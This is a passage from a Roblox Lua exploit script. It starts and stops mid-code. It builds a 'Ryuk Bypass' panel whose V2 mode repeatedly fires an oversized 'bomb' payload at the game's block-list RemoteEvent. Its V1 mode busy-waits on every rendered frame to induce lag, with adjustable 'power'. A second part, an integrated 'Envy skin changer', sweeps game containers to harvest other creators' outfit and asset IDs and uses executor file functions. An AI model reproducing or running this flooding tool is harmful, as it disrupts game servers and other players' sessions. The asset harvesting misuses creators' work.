    local titleAccent_B = mk_frame_B(hdr_B, 48, 39, 32, 2, C_PINK_B)
    titleAccent_B.ZIndex = 12; corner_B(titleAccent_B, 999)

    local closeBtn_B = Instance.new("TextButton", hdr_B)
    closeBtn_B.Size = UDim2.new(0, 20, 0, 20); closeBtn_B.Position = UDim2.new(1, -26, 0, 8)
    closeBtn_B.BackgroundColor3 = C_CARD2_B; closeBtn_B.BorderSizePixel = 0
    closeBtn_B.Text = "✕"; closeBtn_B.TextColor3 = C_DIM_B
    closeBtn_B.Font = Enum.Font.GothamBold; closeBtn_B.TextSize = 9
    closeBtn_B.ZIndex = 13; closeBtn_B.AutoButtonColor = false
    corner_B(closeBtn_B, 5)
    closeBtn_B.MouseButton1Click:Connect(hideMain_B)

    h_divider_B(main_B, 44)

    -- Mode rail
    local MODE_W_B = 96
    local CONTENT_GAP_B = 8
    local tabBg_B = mk_frame_B(main_B, PW_B - PAD_B - MODE_W_B, 52, MODE_W_B, 74, C_CARD2_B)
    tabBg_B.ZIndex = 12; corner_B(tabBg_B, 8)
    mk_stroke_B(tabBg_B, C_BORDER_B, 1)

    local btnPC_B = Instance.new("TextButton", tabBg_B)
    btnPC_B.Size = UDim2.new(1, -8, 0, 30); btnPC_B.Position = UDim2.new(0, 4, 0, 4)
    btnPC_B.BackgroundColor3 = C_PINK_B; btnPC_B.BorderSizePixel = 0
    btnPC_B.Text = "V1"; btnPC_B.TextColor3 = C_WHITE_B
    btnPC_B.Font = Enum.Font.GothamBlack; btnPC_B.TextSize = 11
    btnPC_B.ZIndex = 13; btnPC_B.AutoButtonColor = false
    corner_B(btnPC_B, 6)

    local btnMob_B = Instance.new("TextButton", tabBg_B)
    btnMob_B.Size = UDim2.new(1, -8, 0, 30); btnMob_B.Position = UDim2.new(0, 4, 0, 40)
    btnMob_B.BackgroundTransparency = 1; btnMob_B.BorderSizePixel = 0
    btnMob_B.Text = "V2"; btnMob_B.TextColor3 = C_DIM_B
    btnMob_B.Font = Enum.Font.GothamBold; btnMob_B.TextSize = 11
    btnMob_B.ZIndex = 13; btnMob_B.AutoButtonColor = false
    corner_B(btnMob_B, 6)

    local function updateTabs_B(mode)
        if mode == "V1" then
            TS_Bypass:Create(btnPC_B,  TweenInfo.new(0.14), {BackgroundColor3 = C_PINK_B,  TextColor3 = C_WHITE_B, BackgroundTransparency = 0}):Play()
            TS_Bypass:Create(btnMob_B, TweenInfo.new(0.14), {BackgroundTransparency = 1, TextColor3 = C_DIM_B}):Play()
        else
            TS_Bypass:Create(btnMob_B, TweenInfo.new(0.14), {BackgroundColor3 = C_PINK_B,  TextColor3 = C_WHITE_B, BackgroundTransparency = 0}):Play()
            TS_Bypass:Create(btnPC_B,  TweenInfo.new(0.14), {BackgroundTransparency = 1, TextColor3 = C_DIM_B}):Play()
        end
    end

    -- Stat cards
    local statsY_B    = 52
    local statsH_B    = 74
    local totalW_B    = PW_B - PAD_B * 2 - MODE_W_B - CONTENT_GAP_B
    local gutter_B    = 5
    local cw_B        = math.floor((totalW_B - gutter_B * 2) / 3)
    local remainder_B = totalW_B - gutter_B * 2 - cw_B * 3

    local function mkStatCard_B(xOffset, width, capLabel, valText, valColor)
        local card = mk_frame_B(main_B, PAD_B + xOffset, statsY_B, width, statsH_B, C_CARD_B)
        card.ZIndex = 11; corner_B(card, 8)
        mk_stroke_B(card, C_BORDER_B, 1)
        local val = mk_lbl_B(card, valText, 15, valColor or C_PINK_B, Enum.Font.GothamBlack)
        val.Size = UDim2.new(1, 0, 0, 22); val.Position = UDim2.new(0, 0, 0, 18); val.ZIndex = 12
        local cap = mk_lbl_B(card, capLabel, 7, C_DIM_B, Enum.Font.GothamBold)
        cap.Size = UDim2.new(1, 0, 0, 10); cap.Position = UDim2.new(0, 0, 1, -16); cap.ZIndex = 12
        return card, val, cap
    end

    local _, powerStatLbl_B  = mkStatCard_B(0,           cw_B,               "POWER",  fmtK_Bypass(getCurrentPower_Bypass()), C_PINK_B)
    local _, statusStatLbl_B = mkStatCard_B(cw_B + gutter_B,  cw_B,               "STATUS", "IDLE",                  C_IDLE_B)
    local _, uptimeStatLbl_B = mkStatCard_B(cw_B*2+gutter_B*2, cw_B + remainder_B,  "UPTIME", "00:00",                 C_WHITE_B)

    h_divider_B(main_B, 130)

    -- Power value
    local pvCapLbl_B = mk_lbl_B(main_B, "POWER VALUE", 8, C_DIM_B, Enum.Font.GothamBold, Enum.TextXAlignment.Left)
    pvCapLbl_B.Size = UDim2.new(0, 100, 0, 10); pvCapLbl_B.Position = UDim2.new(0.5, -50, 0, 139)
    pvCapLbl_B.TextXAlignment = Enum.TextXAlignment.Center; pvCapLbl_B.ZIndex = 12

    local pvRow_B = mk_frame_B(main_B, PAD_B, 136, PW_B - PAD_B * 2, 44, C_CARD_B)
    pvRow_B.ZIndex = 11; corner_B(pvRow_B, 10)
    mk_stroke_B(pvRow_B, C_BORDER_B, 1)

    local STEP_B = 5000

    local minusBtn_B = Instance.new("TextButton", pvRow_B)
    minusBtn_B.Size = UDim2.new(0, 34, 0, 34); minusBtn_B.Position = UDim2.new(0, 6, 0.5, -17)
    minusBtn_B.BackgroundColor3 = C_CARD2_B; minusBtn_B.BorderSizePixel = 0
    minusBtn_B.Text = "−"; minusBtn_B.TextColor3 = C_PINK_LT_B
    minusBtn_B.Font = Enum.Font.GothamBlack; minusBtn_B.TextSize = 16
    minusBtn_B.ZIndex = 12; minusBtn_B.AutoButtonColor = false
    corner_B(minusBtn_B, 999); mk_stroke_B(minusBtn_B, C_BORDER_B, 1)

    local pvNumLbl_B = mk_lbl_B(pvRow_B, tostring(getCurrentPower_Bypass()), 18, C_PINK_B, Enum.Font.GothamBlack)
    pvNumLbl_B.Size = UDim2.new(1, -100, 0, 26); pvNumLbl_B.Position = UDim2.new(0, 50, 0, 15)
    pvNumLbl_B.TextXAlignment = Enum.TextXAlignment.Center; pvNumLbl_B.ZIndex = 12

    local plusBtn_B = Instance.new("TextButton", pvRow_B)
    plusBtn_B.Size = UDim2.new(0, 34, 0, 34); plusBtn_B.Position = UDim2.new(1, -40, 0.5, -17)
    plusBtn_B.BackgroundColor3 = C_CARD2_B; plusBtn_B.BorderSizePixel = 0
    plusBtn_B.Text = "+"; plusBtn_B.TextColor3 = C_PINK_LT_B
    plusBtn_B.Font = Enum.Font.GothamBlack; plusBtn_B.TextSize = 16
    plusBtn_B.ZIndex = 12; plusBtn_B.AutoButtonColor = false
    corner_B(plusBtn_B, 999); mk_stroke_B(plusBtn_B, C_BORDER_B, 1)

    h_divider_B(main_B, 184)

    -- Hotkey cards
    local hotkeyGap_B = 8
    local hotkeyW_B = math.floor((PW_B - PAD_B * 2 - hotkeyGap_B) / 2)
    local kbRowF_B = mk_frame_B(main_B, PAD_B, 190, hotkeyW_B, 44, C_CARD_B)
    kbRowF_B.ZIndex = 11; corner_B(kbRowF_B, 10); mk_stroke_B(kbRowF_B, C_BORDER_B, 1)

    local kbCapLbl_B = mk_lbl_B(kbRowF_B, "HOTKEY", 9, C_DIM_B, Enum.Font.GothamBold, Enum.TextXAlignment.Left)
    kbCapLbl_B.Size = UDim2.new(0, 80, 0, 10); kbCapLbl_B.Position = UDim2.new(0, 8, 0, 6); kbCapLbl_B.ZIndex = 12

    local kbBadge_B = mk_frame_B(kbRowF_B, 0, 20, 60, 20, C_CARD_B)
    kbBadge_B.Position = UDim2.new(0.5, -30, 0, 20)
    kbBadge_B.ZIndex = 12; corner_B(kbBadge_B, 6)
    mk_stroke_B(kbBadge_B, C_PINK_B, 1.1)
    local kbKeyLbl_B = mk_lbl_B(kbBadge_B, "[" .. Config_Bypass.Keybind .. "]", 11, C_PINK_B, Enum.Font.GothamBlack)
    kbKeyLbl_B.Size = UDim2.new(1, 0, 1, 0); kbKeyLbl_B.ZIndex = 13

    local kbEditBtn_B = Instance.new("TextButton", kbRowF_B)
    kbEditBtn_B.Size = UDim2.new(0, 22, 0, 22); kbEditBtn_B.Position = UDim2.new(1, -28, 0, 4)
    kbEditBtn_B.BackgroundColor3 = C_CARD2_B; kbEditBtn_B.BorderSizePixel = 0
    kbEditBtn_B.Text = "✎"; kbEditBtn_B.TextColor3 = C_PINK_LT_B
    kbEditBtn_B.Font = Enum.Font.GothamBold; kbEditBtn_B.TextSize = 11
    kbEditBtn_B.ZIndex = 12; kbEditBtn_B.AutoButtonColor = false
    corner_B(kbEditBtn_B, 999); mk_stroke_B(kbEditBtn_B, C_BORDER_B, 1)

    local padRowF_B = mk_frame_B(main_B, PAD_B + hotkeyW_B + hotkeyGap_B, 190, hotkeyW_B, 44, C_CARD_B)
    padRowF_B.ZIndex = 11; corner_B(padRowF_B, 10); mk_stroke_B(padRowF_B, C_BORDER_B, 1)

    local padCapLbl_B = mk_lbl_B(padRowF_B, "CONTROLLER", 9, C_DIM_B, Enum.Font.GothamBold, Enum.TextXAlignment.Left)
    padCapLbl_B.Size = UDim2.new(0, 90, 0, 10); padCapLbl_B.Position = UDim2.new(0, 8, 0, 6); padCapLbl_B.ZIndex = 12

    local padBadge_B = mk_frame_B(padRowF_B, 0, 20, 60, 20, C_CARD_B)
    padBadge_B.Position = UDim2.new(0.5, -30, 0, 20)
    padBadge_B.ZIndex = 12; corner_B(padBadge_B, 6)
    mk_stroke_B(padBadge_B, C_PINK_B, 1.1)
    local padKeyLbl_B = mk_lbl_B(padBadge_B, gamepadKeyLabel_Bypass(Config_Bypass.ControllerKeybind), 10, C_PINK_B, Enum.Font.GothamBlack)
    padKeyLbl_B.Size = UDim2.new(1, 0, 1, 0); padKeyLbl_B.ZIndex = 13

    local padEditBtn_B = Instance.new("TextButton", padRowF_B)
    padEditBtn_B.Size = UDim2.new(0, 22, 0, 22); padEditBtn_B.Position = UDim2.new(1, -28, 0, 4)
    padEditBtn_B.BackgroundColor3 = C_CARD2_B; padEditBtn_B.BorderSizePixel = 0
    padEditBtn_B.Text = "✎"; padEditBtn_B.TextColor3 = C_PINK_LT_B
    padEditBtn_B.Font = Enum.Font.GothamBold; padEditBtn_B.TextSize = 11
    padEditBtn_B.ZIndex = 12; padEditBtn_B.AutoButtonColor = false
    corner_B(padEditBtn_B, 999); mk_stroke_B(padEditBtn_B, C_BORDER_B, 1)

    h_divider_B(main_B, 238)

    -- Engage button
    local engRow_B = mk_frame_B(main_B, PAD_B, 242, PW_B - PAD_B * 2, 32, C_CARD_B)
    engRow_B.ZIndex = 11; corner_B(engRow_B, 10)
    local engStroke_B = mk_stroke_B(engRow_B, C_BORDER_B, 1.2)

    local engBtn_B = mk_btn_B(engRow_B, 0, 0, PW_B - PAD_B * 2, 32, C_CARD_B)
    engBtn_B.BackgroundTransparency = 1; engBtn_B.ZIndex = 12

    local engTitleLbl_B = mk_lbl_B(engRow_B, "ENGAGE BYPASS", 12, C_WHITE_B, Enum.Font.GothamBlack, Enum.TextXAlignment.Left)
    engTitleLbl_B.Size = UDim2.new(1, -76, 0, 15); engTitleLbl_B.Position = UDim2.new(0, 64, 0, 2); engTitleLbl_B.ZIndex = 12

    local engSubLbl_B = mk_lbl_B(engRow_B, "tap to activate", 8, C_DIM_B, Enum.Font.Gotham, Enum.TextXAlignment.Left)
    engSubLbl_B.Size = UDim2.new(1, -76, 0, 11); engSubLbl_B.Position = UDim2.new(0, 64, 0, 17); engSubLbl_B.ZIndex = 12

    local pillTrack_B = mk_frame_B(engRow_B, 0, 0, 42, 22, C_CARD2_B)
    pillTrack_B.Position = UDim2.new(0, 12, 0.5, -11); pillTrack_B.Size = UDim2.new(0, 42, 0, 22)
    pillTrack_B.ZIndex = 12; corner_B(pillTrack_B, 999); mk_stroke_B(pillTrack_B, C_BORDER_B, 1)

    local pillDot_B = mk_frame_B(pillTrack_B, 2, 2, 18, 18, C_DIM_B)
    pillDot_B.ZIndex = 13; corner_B(pillDot_B, 999)

    -- Wordmark
    local discLbl_B = mk_lbl_B(main_B, "RYUK BYPASS", 9, C_WHITE_B, Enum.Font.GothamBold)
    discLbl_B.Size = UDim2.new(0, 104, 0, 12); discLbl_B.Position = UDim2.new(1, -144, 0, 15); discLbl_B.ZIndex = 12
    local dg_B = Instance.new("UIGradient", discLbl_B)
    dg_B.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, Color3.fromRGB(130, 130, 138)),
        ColorSequenceKeypoint.new(0.5, Color3.fromRGB(235, 235, 238)),
        ColorSequenceKeypoint.new(1, Color3.fromRGB(130, 130, 138)),
    })
    task.spawn(function()
        local t = 0
        while discLbl_B and discLbl_B.Parent do
            t = t + 0.025; dg_B.Offset = Vector2.new(math.sin(t) * 0.5, 0); task.wait(0.04)
        end
    end)

    -- Runtime state
    local running_B = false
    local bomb_B = nil
    local spamThread_B = nil
    local lagConn_B = nil
    local listeningKB_B = false
    local listeningPad_B = false
    local uptimeStart_B = 0

    task.spawn(function()
        while gui_Bypass.Parent do
            if running_B then
                local elapsed = math.floor(tick() - uptimeStart_B)
                local mm = math.floor(elapsed / 60)
                local ss = elapsed % 60
                uptimeStatLbl_B.Text = string.format("%02d:%02d", mm, ss)
            end
            task.wait(1)
        end
    end)

    local function setVisual_B(on)
        if on then
            TS_Bypass:Create(engRow_B,    TweenInfo.new(0.15), {BackgroundColor3 = Color3.fromRGB(42, 42, 46)}):Play()
            TS_Bypass:Create(engStroke_B, TweenInfo.new(0.15), {Color = C_PINK_B, Transparency = 0.1}):Play()
            TS_Bypass:Create(engTitleLbl_B, TweenInfo.new(0.1), {TextColor3 = C_PINK_LT_B}):Play()
            TS_Bypass:Create(engSubLbl_B,   TweenInfo.new(0.1), {TextColor3 = C_PINK_B}):Play()
            TS_Bypass:Create(pillDot_B, TweenInfo.new(0.18, Enum.EasingStyle.Quad),
                {Position = UDim2.new(1, -20, 0, 2), BackgroundColor3 = C_PINK_B}):Play()
            TS_Bypass:Create(pillTrack_B, TweenInfo.new(0.15), {BackgroundColor3 = C_PINK_DK_B}):Play()
            TS_Bypass:Create(statusStatLbl_B, TweenInfo.new(0.1), {TextColor3 = C_PINK_LT_B}):Play()
            statusStatLbl_B.Text = "ACTIVE"
        else
            TS_Bypass:Create(engRow_B,    TweenInfo.new(0.15), {BackgroundColor3 = C_CARD_B}):Play()
            TS_Bypass:Create(engStroke_B, TweenInfo.new(0.15), {Color = C_BORDER_B, Transparency = 0}):Play()
            TS_Bypass:Create(engTitleLbl_B, TweenInfo.new(0.1), {TextColor3 = C_WHITE_B}):Play()
            TS_Bypass:Create(engSubLbl_B,   TweenInfo.new(0.1), {TextColor3 = C_DIM_B}):Play()
            TS_Bypass:Create(pillDot_B, TweenInfo.new(0.18, Enum.EasingStyle.Quad),
                {Position = UDim2.new(0, 2, 0, 2), BackgroundColor3 = C_DIM_B}):Play()
            TS_Bypass:Create(pillTrack_B, TweenInfo.new(0.15), {BackgroundColor3 = C_CARD2_B}):Play()
            TS_Bypass:Create(statusStatLbl_B, TweenInfo.new(0.1), {TextColor3 = C_IDLE_B}):Play()
            statusStatLbl_B.Text = "IDLE"
            uptimeStatLbl_B.Text = "00:00"
        end
    end

    local function restartSpamLoop_B()
        if not running_B then return end
        if spamThread_B then pcall(function() task.cancel(spamThread_B) end) end
        bomb_B = buildBomb_Bypass(getCurrentPower_Bypass())
        local rrs    = game:FindFirstChild("RobloxReplicatedStorage")
        local remote = nil
        if rrs then
            for _, name in ipairs({"SetPlayerBlockList", "UpdatePlayerBlockList", "SetBlockList", "UpdateBlockList"}) do
                local candidate = rrs:FindFirstChild(name)
                if candidate and candidate:IsA("RemoteEvent") then remote = candidate; break end
            end
            if not remote then
                for _, candidate in ipairs(rrs:GetChildren()) do
                    if candidate:IsA("RemoteEvent") and candidate.Name:find("Block") then remote = candidate; break end
                end
            end
        end
        if not remote then
            warn("[Ryuk Bypass] Block-list remote not found")
            return
        end
        spamThread_B = task.spawn(function()
            while running_B do
                pcall(function() remote:FireServer(bomb_B) end)
                task.wait(Config_Bypass.SpamDelay)
            end
        end)
        speedBypassThread = spamThread_B
    end

    local function startV1_B()
        if lagConn_B then lagConn_B:Disconnect() end
        lagConn_B = RunService.RenderStepped:Connect(function()
            if not running_B then return end
            local startTime = tick()
            local duration = ((getCurrentPower_Bypass() - 10000) / 490000) * 0.2
            while tick() - startTime < duration do end
        end)
    end

    local function stopBypass_B()
        if spamThread_B then pcall(function() task.cancel(spamThread_B) end) end
        if lagConn_B then lagConn_B:Disconnect(); lagConn_B = nil end
        bomb_B = nil
        spamThread_B = nil
        speedBypassThread = nil
        speedBypassRunning = false
    end

    speedBypassStop = stopBypass_B

    local function Toggle_Bypass()
        running_B = not running_B
        speedBypassRunning = running_B
        if running_B then
            uptimeStart_B = tick()
            if Config_Bypass.Mode == "V1" then startV1_B() else restartSpamLoop_B() end
            setVisual_B(true)
        else
            stopBypass_B()
            setVisual_B(false)
        end
    end

    local function setPower_B(n)
        n = math.clamp(n, 60000, 400000)
        Config_Bypass.Power = n
        pvNumLbl_B.Text    = tostring(n)
        powerStatLbl_B.Text = fmtK_Bypass(n)
        SaveConfig_Bypass()
        if running_B and Config_Bypass.Mode == "V2" then restartSpamLoop_B() end
    end

    local function switchMode_B(newMode)
        if running_B then Toggle_Bypass() end
        Config_Bypass.Mode = newMode
        updateTabs_B(newMode)
        pvNumLbl_B.Text     = tostring(getCurrentPower_Bypass())
        powerStatLbl_B.Text = fmtK_Bypass(getCurrentPower_Bypass())
        SaveConfig_Bypass()
    end

    -- Connections
    engBtn_B.MouseButton1Click:Connect(Toggle_Bypass)
    engBtn_B.MouseEnter:Connect(function()
        if not running_B then
            TS_Bypass:Create(engRow_B, TweenInfo.new(0.1), {BackgroundColor3 = C_CARD2_B}):Play()
        end
    end)
    engBtn_B.MouseLeave:Connect(function()
        if not running_B then
            TS_Bypass:Create(engRow_B, TweenInfo.new(0.1), {BackgroundColor3 = C_CARD_B}):Play()
        end
    end)

    btnPC_B.MouseButton1Click:Connect(function()  switchMode_B("V1") end)
    btnMob_B.MouseButton1Click:Connect(function() switchMode_B("V2") end)

    minusBtn_B.MouseButton1Click:Connect(function()
        setPower_B(getCurrentPower_Bypass() - STEP_B)
        TS_Bypass:Create(minusBtn_B, TweenInfo.new(0.07), {BackgroundColor3 = C_PINK_DK_B}):Play()
        task.delay(0.12, function() TS_Bypass:Create(minusBtn_B, TweenInfo.new(0.08), {BackgroundColor3 = C_CARD2_B}):Play() end)
    end)
    plusBtn_B.MouseButton1Click:Connect(function()
        setPower_B(getCurrentPower_Bypass() + STEP_B)
        TS_Bypass:Create(plusBtn_B, TweenInfo.new(0.07), {BackgroundColor3 = C_PINK_DK_B}):Play()
        task.delay(0.12, function() TS_Bypass:Create(plusBtn_B, TweenInfo.new(0.08), {BackgroundColor3 = C_CARD2_B}):Play() end)
    end)

    kbEditBtn_B.MouseButton1Click:Connect(function()
        if listeningKB_B or listeningPad_B then return end
        listeningKB_B = true
        kbKeyLbl_B.Text = "[...]"
        kbKeyLbl_B.TextColor3 = Color3.fromRGB(210, 210, 216)
        kbEditBtn_B.TextColor3 = Color3.fromRGB(210, 210, 216)
    end)

    padEditBtn_B.MouseButton1Click:Connect(function()
        if listeningKB_B or listeningPad_B then return end
        listeningPad_B = true
        padKeyLbl_B.Text = "[...]"
        padKeyLbl_B.TextColor3 = Color3.fromRGB(210, 210, 216)
        padEditBtn_B.TextColor3 = Color3.fromRGB(210, 210, 216)
    end)

    UIS_Bypass.InputBegan:Connect(function(input, gpe)
        if gpe then return end
        if listeningKB_B then
            if input.UserInputType == Enum.UserInputType.Keyboard then
                Config_Bypass.Keybind = input.KeyCode.Name
                kbKeyLbl_B.Text       = "[" .. Config_Bypass.Keybind .. "]"
                kbKeyLbl_B.TextColor3 = C_PINK_B
                kbEditBtn_B.TextColor3 = C_DIM_B
                listeningKB_B = false
                SaveConfig_Bypass()
            end
        elseif listeningPad_B then
            local keyName = input.KeyCode.Name
            local isController = string.sub(input.UserInputType.Name, 1, 7) == "Gamepad"
            local isButton = string.sub(keyName, 1, 6) == "Button" or string.sub(keyName, 1, 4) == "DPad"
            if isController and isButton then
                Config_Bypass.ControllerKeybind = keyName
                padKeyLbl_B.Text = gamepadKeyLabel_Bypass(keyName)
                padKeyLbl_B.TextColor3 = C_PINK_B
                padEditBtn_B.TextColor3 = C_DIM_B
                listeningPad_B = false
                SaveConfig_Bypass()
            end
        elseif input.UserInputType == Enum.UserInputType.Keyboard
           and input.KeyCode == Enum.KeyCode.LeftControl then
            toggleMain_B()
        elseif input.UserInputType == Enum.UserInputType.Keyboard
           and input.KeyCode.Name == Config_Bypass.Keybind then
            Toggle_Bypass()
        elseif string.sub(input.UserInputType.Name, 1, 7) == "Gamepad"
           and input.KeyCode.Name == Config_Bypass.ControllerKeybind then
            Toggle_Bypass()
        end
    end)

    -- init state
    updateTabs_B(Config_Bypass.Mode)
    pvNumLbl_B.Text     = tostring(getCurrentPower_Bypass())
    powerStatLbl_B.Text = fmtK_Bypass(getCurrentPower_Bypass())
    setVisual_B(false)
    print("[Ryuk Bypass] UI ready · Left Control toggles UI · [" .. Config_Bypass.Keybind .. "] / " .. gamepadKeyLabel_Bypass(Config_Bypass.ControllerKeybind) .. " toggles bypass")
end

local function toggleSpeedBypassUI()
    if not speedBypassRef or not speedBypassRef.Parent then
        createSpeedBypassUI()
    else
        speedBypassRef.Enabled = not speedBypassRef.Enabled
        speedBypassRef.Visible = speedBypassRef.Enabled
        if speedBypassRef.Enabled then
            pcall(function() speedBypassRef:FindFirstChild("Main").Visible = true end)
        end
    end
end

-- ============================================================
-- SKIN CHANGER UI (integrated from Envy)
-- ============================================================
local skinChangerRef = nil
local skinChangerOpen = false

local function destroySkinChangerUI()
    if skinChangerRef then
        pcall(function() skinChangerRef:Destroy() end)
        skinChangerRef = nil
    end
    skinChangerOpen = false
end

local function createSkinChangerUI()
    if skinChangerRef and skinChangerRef.Parent then return end
    destroySkinChangerUI()

    -- ============================================================
    -- ENVY SKIN CHANGER (full integration)
    -- ============================================================
    local Players      = game:GetService("Players")
    local UIS          = game:GetService("UserInputService")
    local CoreGui      = game:GetService("CoreGui")
    local LP           = Players.LocalPlayer

    -- // THEME
    local BG       = Color3.fromRGB(0, 0, 0)
    local CARD_BG  = Color3.fromRGB(14, 14, 14)
    local CARD_HOV = Color3.fromRGB(24, 24, 24)
    local BORDER   = Color3.fromRGB(40, 40, 40)
    local BORDER2  = Color3.fromRGB(70, 70, 70)
    local WHITE    = Color3.fromRGB(255, 255, 255)
    local DIM      = Color3.fromRGB(150, 150, 150)

    -- ============================================================
    -- SCANNER
    -- ============================================================

    -- property -> classes it can appear on (we just probe by pcall)
    local ASSET_PROPS = {
        "Texture", "TextureID", "TextureId", "MeshId", "MeshID",
        "SoundId", "Image", "AnimationId", "Graphic", "ShirtTemplate",
        "PantsTemplate", "TextureBlock", "SkyboxBk", "SkyboxDn", "SkyboxFt",
        "SkyboxLf", "SkyboxRt", "SkyboxUp", "MoonTextureId", "SunTextureId",
        "HeadColor3", -- ignored (non string) but harmless
        "ColorMap", "MetalnessMap", "NormalMap", "RoughnessMap",
    }

    -- every container in the current game worth sweeping (Players is excluded on purpose)
    local SCAN_ROOTS = {
        "Workspace", "ReplicatedStorage", "ReplicatedFirst", "Lighting", "SoundService",
        "StarterGui", "StarterPack", "StarterPlayer", "MaterialService", "TextChatService",
        "Chat", "Teams", "ServerStorage", "ServerScriptService",
    }

    -- true only for REAL player avatars (the ones we must never save)
    local function isRealPlayerCharacter(model)
        if not model then return false end
        if Players:GetPlayerFromCharacter(model) then return true end
        if model:IsDescendantOf(Players) then return true end
        -- a model named exactly like a player in the server is almost certainly their avatar
        for _, plr in ipairs(Players:GetPlayers()) do
            if model.Name == plr.Name then return true end
            local char = plr.Character
            if char and (model == char or model:IsDescendantOf(char)) then return true end
        end
        return false
    end

    local function isPlayerOwned(inst)
        if inst:IsDescendantOf(Players) then return true end
        for _, plr in ipairs(Players:GetPlayers()) do
            local char = plr.Character
            if char and (inst == char or inst:IsDescendantOf(char)) then
                return true
            end
        end
        -- NPC / mannequin / display dummies are KEPT on purpose (that's the outfit source);
        -- only real player avatars are skipped.
        local model = inst:FindFirstAncestorOfClass("Model")
        while model do
            if isRealPlayerCharacter(model) then return true end
            model = model:FindFirstAncestorOfClass("Model")
        end
        return false
    end

    local function extractId(str)
        if typeof(str) ~= "string" or str == "" then return nil end
        local id = str:match("(%d+)")
        if not id then return nil end
        if not (str:lower():find("rbxassetid") or str:lower():find("assetid") or str:lower():find("asset/")) then
            return nil
        end
        return id
    end

    -- results: array of { id = "123", source = "Decal.Texture", path = "..." }
    local Results = {}
    local Seen = {}
    -- outfits: array of { name, path, items = { {kind, id, name} } }
    local Outfits = {}          -- outfits found in the latest scan (deduped)
    local OutfitLimit = 0       -- 0 = no limit; otherwise stop the scan at this many outfits
    local SavedOutfits = {}     -- every unique outfit ever found this session (never cleared)
    local OutfitSigs = {}
    local FavouriteSigs = {}       -- signature -> true, stops duplicates from being stored twice
    -- // FAVOURITES PERSISTENCE
    local function saveFavourites()
        local favs = {}
        for sig, _ in pairs(FavouriteSigs) do table.insert(favs, sig) end
        pcall(function()
            if writefile then
                writefile("envy_favourites.json", game:GetService("HttpService"):JSONEncode(favs))
            end
        end)
    end
    local function loadFavourites()
        pcall(function()
            if not (readfile and isfile and isfile("envy_favourites.json")) then return end
            local data = readfile("envy_favourites.json")
            if not data or data == "" then return end
            local favs = game:GetService("HttpService"):JSONDecode(data)
            for _, sig in ipairs(favs or {}) do FavouriteSigs[sig] = true end
        end)
    end
    loadFavourites()
    -- signature -> entry, so a saved file can complete an entry registered earlier
    -- without rebuild data (and a fresh scan can upgrade a file-loaded entry)
    local EntryBySig = {}
    local function hasRigData(d)
        return type(d) == "table" and type(d.parts) == "table" and next(d.parts) ~= nil
    end

    -- a stable fingerprint for an outfit so the same set of items is never stored twice
    local function outfitSignature(items, body)
        local parts = {}
        for _, it in ipairs(items or {}) do
            table.insert(parts, tostring(it.kind) .. ":" .. tostring(it.id))
        end
        table.sort(parts)
        local sig = table.concat(parts, "|")
        if body then
            local bits = {}
            for k, v in pairs(body) do
                if type(v) == "number" then table.insert(bits, k .. "=" .. string.format("%.3f", v)) end
            end
            table.sort(bits)
            sig = sig .. "#" .. table.concat(bits, ",")
        end
        return sig
    end

    -- accessory slot -> readable kind (hair, hats, face decorations, etc.)
    local ACC_KIND = {
        Hair = "Hair", Hat = "Hat", Face = "FaceAccessory", Neck = "Neck",
        Shoulder = "Shoulder", Front = "Front", Back = "Back", Waist = "Waist",
        Eyebrow = "Eyebrow", Eyelash = "Eyelash",
        TShirt = "LayeredTShirt", Shirt = "LayeredShirt", Pants = "LayeredPants",
        Jacket = "Jacket", Sweater = "Sweater", Shorts = "Shorts",
        LeftShoe = "LeftShoe", RightShoe = "RightShoe", DressSkirt = "DressSkirt",
    }

    local function accKind(acc)
        local ok, at = pcall(function() return acc.AccessoryType end)
        if ok and at then
            local n = tostring(at):gsub("^Enum%.AccessoryType%.", "")
            if ACC_KIND[n] then return ACC_KIND[n] end
            if n ~= "Unknown" then return n end
        end
        local low = acc.Name:lower()
        if low:find("hair") then return "Hair" end
        if low:find("hat") or low:find("cap") then return "Hat" end
        return "Accessory"
    end

    -- pull every wearable asset off a character/mannequin model
    -- ============================================================
    -- OUTFIT CAPTURE
    -- Everything the game's own Wear button uses is recorded here:
    --   * the mannequin's full HumanoidDescription (every asset field, ordered
    --     layered/rigid accessories, animations, scales, body colors)
    --   * raw limb geometry (MeshId / TextureID / size / colour / transparency)
    --     as a backup for bundles the description reports as 0
    --   * classic clothing, face, decals and expressions for the id list
    -- ============================================================

    -- every asset-id field on a HumanoidDescription
    local DESC_NUM_FIELDS = {
        "Face", "Head", "Torso", "LeftArm", "RightArm", "LeftLeg", "RightLeg",
        "Shirt", "Pants", "GraphicTShirt",
        "ClimbAnimation", "FallAnimation", "IdleAnimation", "JumpAnimation",
        "RunAnimation", "SwimAnimation", "WalkAnimation", "MoodAnimation", "DeathAnimation",
    }
    local DESC_STR_FIELDS = {
        "BackAccessory", "FaceAccessory", "FrontAccessory", "HairAccessory",
        "HatAccessory", "NeckAccessory", "ShouldersAccessory", "WaistAccessory",
    }
    -- both spellings exist across engine versions, we probe each one
    local DESC_SCALE_FIELDS = {
        "HeightScale", "WidthScale", "DepthScale", "HeadScale", "BodyTypeScale", "ProportionScale",
        "Height", "Width", "Depth",
    }
    local DESC_COLOR_FIELDS = {
        "HeadColor", "TorsoColor", "LeftArmColor", "RightArmColor", "LeftLegColor", "RightLegColor",
    }

    local RIG_LIMBS = {
        "Head", "Torso", "Left Arm", "Right Arm", "Left Leg", "Right Leg",
        "UpperTorso", "LowerTorso", "LeftUpperArm", "LeftLowerArm", "LeftHand",
        "RightUpperArm", "RightLowerArm", "RightHand", "LeftUpperLeg", "LeftLowerLeg",
        "LeftFoot", "RightUpperLeg", "RightLowerLeg", "RightFoot",
    }
    local LIMBS = RIG_LIMBS

    -- turn a live HumanoidDescription into a plain, safe-to-keep snapshot table
    local function snapshotDescription(desc)
        if not desc then return nil end
        local snap = { nums = {}, strs = {}, scales = {}, colors = {}, accessories = nil }
        for _, f in ipairs(DESC_NUM_FIELDS) do
            local ok, v = pcall(function() return desc[f] end)
            if ok and type(v) == "number" then snap.nums[f] = v end
        end
        for _, f in ipairs(DESC_STR_FIELDS) do
            local ok, v = pcall(function() return desc[f] end)
            if ok and type(v) == "string" and v ~= "" then snap.strs[f] = v end
        end
        for _, f in ipairs(DESC_SCALE_FIELDS) do
            local ok, v = pcall(function() return desc[f] end)
            if ok and type(v) == "number" then snap.scales[f] = v end
        end
        for _, f in ipairs(DESC_COLOR_FIELDS) do
            local ok, v = pcall(function() return desc[f] end)
